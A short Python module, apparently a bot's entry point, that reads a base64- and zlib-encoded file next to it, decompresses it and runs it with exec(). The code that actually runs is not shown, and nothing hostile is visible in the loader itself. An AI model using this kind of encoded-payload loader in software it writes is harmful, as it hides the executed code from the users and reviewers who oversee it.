"""Restored original bot (compressed payload)."""
from __future__ import annotations
import base64
import sys
import zlib
from pathlib import Path as _Path

_HERE = _Path(__file__).resolve().parent
_ROOT = _HERE.parent
if str(_ROOT) not in sys.path:
    sys.path.insert(0, str(_ROOT))

_payload = (_HERE / "_body.z64").read_text().strip()
_code = zlib.decompress(base64.b64decode(_payload))
exec(compile(_code, str(_HERE / "_original.py"), "exec"), globals())
